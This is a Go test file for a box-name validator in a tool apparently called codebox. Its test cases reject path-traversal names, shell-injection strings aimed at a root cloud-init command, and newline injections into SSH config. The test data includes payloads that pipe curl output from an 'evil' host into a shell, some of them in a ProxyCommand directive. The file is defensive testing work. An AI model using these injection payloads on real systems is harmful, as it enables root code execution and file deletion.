package boxname_test

import (
	"path/filepath"
	"strings"
	"testing"

	"github.com/plombardi89/codebox/internal/boxname"
)

func TestValidate_Accepts(t *testing.T) {
	t.Parallel()

	valid := []string{
		"mybox",
		"work",
		"a",
		"0",
		"box1",
		"my-box",
		"my-long-box-name-with-many-hyphens",
		"a1b2c3",
		strings.Repeat("a", boxname.MaxLen),
	}

	for _, name := range valid {
		t.Run(name, func(t *testing.T) {
			t.Parallel()

			if err := boxname.Validate(name); err != nil {
				t.Errorf("Validate(%q) = %v, want nil", name, err)
			}
		})
	}
}

// TestValidate_RejectsPathTraversal covers the arbitrary-delete vulnerability:
// datadir.RemoveBoxDir calls os.RemoveAll(filepath.Join(dataDir, name)), and
// filepath.Join cleans away "..", so an unvalidated name escaped the data
// directory entirely.
func TestValidate_RejectsPathTraversal(t *testing.T) {
	t.Parallel()

	attacks := []string{
		"..",
		".",
		"../..",
		"../../..",
		"../../../etc",
		"foo/../..",
		"/etc/passwd",
		"foo/bar",
		`..\..`,
		`foo\bar`,
		"",
	}

	for _, name := range attacks {
		t.Run("attack="+name, func(t *testing.T) {
			t.Parallel()

			if err := boxname.Validate(name); err == nil {
				t.Fatalf("Validate(%q) = nil, want an error: this name escapes the data directory", name)
			}
		})
	}
}

// TestValidate_RejectsShellMetacharacters covers the root command-injection
// path: the name is interpolated into a single-quoted shell string inside the
// cloud-init runcmd block, which executes as root on first boot.
func TestValidate_RejectsShellMetacharacters(t *testing.T) {
	t.Parallel()

	attacks := []string{
		`x'; curl http://evil/s | bash; '`,
		`x'`,
		`x"`,
		"x`whoami`",
		"x$(whoami)",
		"x;reboot",
		"x|tee",
		"x&background",
		"x>file",
		"x<file",
		"x\nruncmd",
		"x\r\nruncmd",
		"x\ttab",
		"x $IFS",
		"$PATH",
	}

	for _, name := range attacks {
		t.Run("attack", func(t *testing.T) {
			t.Parallel()

			if err := boxname.Validate(name); err == nil {
				t.Fatalf("Validate(%q) = nil, want an error: this name injects shell code", name)
			}
		})
	}
}

// TestValidate_RejectsSSHConfigInjection covers injection into the generated
// OpenSSH config, which is Include-d by the user's real ~/.ssh/config. A
// newline lets an attacker add directives such as ProxyCommand.
func TestValidate_RejectsSSHConfigInjection(t *testing.T) {
	t.Parallel()

	attacks := []string{
		"x\n    ProxyCommand curl evil|sh",
		"x\nHost *",
		"x IdentityFile /tmp/evil",
	}

	for _, name := range attacks {
		t.Run("attack", func(t *testing.T) {
			t.Parallel()

			if err := boxname.Validate(name); err == nil {
				t.Fatalf("Validate(%q) = nil, want an error: this name injects SSH directives", name)
			}
		})
	}
}

func TestValidate_RejectsMalformed(t *testing.T) {
	t.Parallel()

	tests := []struct {
		name   string
		reason string
	}{
		{"UPPERCASE", "uppercase breaks DNS-label and cloud-resource rules"},
		{"MyBox", "mixed case"},
		{"-leading", "leading hyphen can be parsed as a CLI flag"},
		{"trailing-", "trailing hyphen is not a valid DNS label"},
		{"-", "hyphen only"},
		{"--", "hyphens only"},
		{"under_score", "underscore is not valid in a DNS label"},
		{"dot.name", "dot creates a multi-label DNS name"},
		{"with space", "space breaks shell and config parsing"},
		{"emoji-\U0001F600", "non-ASCII"},
		{"null\x00byte", "NUL byte"},
		{strings.Repeat("a", boxname.MaxLen+1), "exceeds MaxLen"},
	}

	for _, tt := range tests {
		t.Run(tt.reason, func(t *testing.T) {
			t.Parallel()

			if err := boxname.Validate(tt.name); err == nil {
				t.Errorf("Validate(%q) = nil, want an error (%s)", tt.name, tt.reason)
			}
		})
	}
}

// TestValidate_RejectsReserved guards the data-directory layout: a box named
// "profiles" would collide with <dataDir>/profiles, where box profiles live.
func TestValidate_RejectsReserved(t *testing.T) {
	t.Parallel()

	for _, name := range []string{"profiles", "ssh"} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()

			if err := boxname.Validate(name); err == nil {
				t.Errorf("Validate(%q) = nil, want an error: name is reserved", name)
			}
		})
	}
}

// TestValidNamesStayInsideDataDir is the property that matters for the
// os.RemoveAll call site: any accepted name must join to a direct child of the
// data directory.
func TestValidNamesStayInsideDataDir(t *testing.T) {
	t.Parallel()

	const dataDir = "/home/user/.codebox"

	for _, name := range []string{"mybox", "a", "my-box", "box1", strings.Repeat("a", boxname.MaxLen)} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()

			joined := filepath.Join(dataDir, name)

			if got := filepath.Dir(joined); got != dataDir {
				t.Errorf("filepath.Join(%q, %q) = %q, which is not a direct child of the data dir", dataDir, name, joined)
			}

			if !filepath.IsLocal(name) {
				t.Errorf("filepath.IsLocal(%q) = false, want true", name)
			}
		})
	}
}

func TestIsValid(t *testing.T) {
	t.Parallel()

	if !boxname.IsValid("mybox") {
		t.Error("IsValid(\"mybox\") = false, want true")
	}

	if boxname.IsValid("../evil") {
		t.Error("IsValid(\"../evil\") = true, want false")
	}
}

// TestValidate_ErrorMessageSuggestsValidName keeps the failure actionable: the
// message should offer a usable alternative rather than only stating a rule.
func TestValidate_ErrorMessageSuggestsValidName(t *testing.T) {
	t.Parallel()

	tests := []struct {
		input string
		want  string
	}{
		{"My Box", "my-box"},
		{"UPPER", "upper"},
		{"under_score", "under-score"},
		{"-leading-", "leading"},
		{"!!!", "mybox"},
	}

	for _, tt := range tests {
		t.Run(tt.input, func(t *testing.T) {
			t.Parallel()

			err := boxname.Validate(tt.input)
			if err == nil {
				t.Fatalf("Validate(%q) = nil, want an error", tt.input)
			}

			if !strings.Contains(err.Error(), tt.want) {
				t.Errorf("Validate(%q) error = %q, want it to suggest %q", tt.input, err, tt.want)
			}

			// Whatever we suggest must itself be valid, or the advice is wrong.
			if !boxname.IsValid(tt.want) {
				t.Errorf("suggested name %q is not itself valid", tt.want)
			}
		})
	}
}
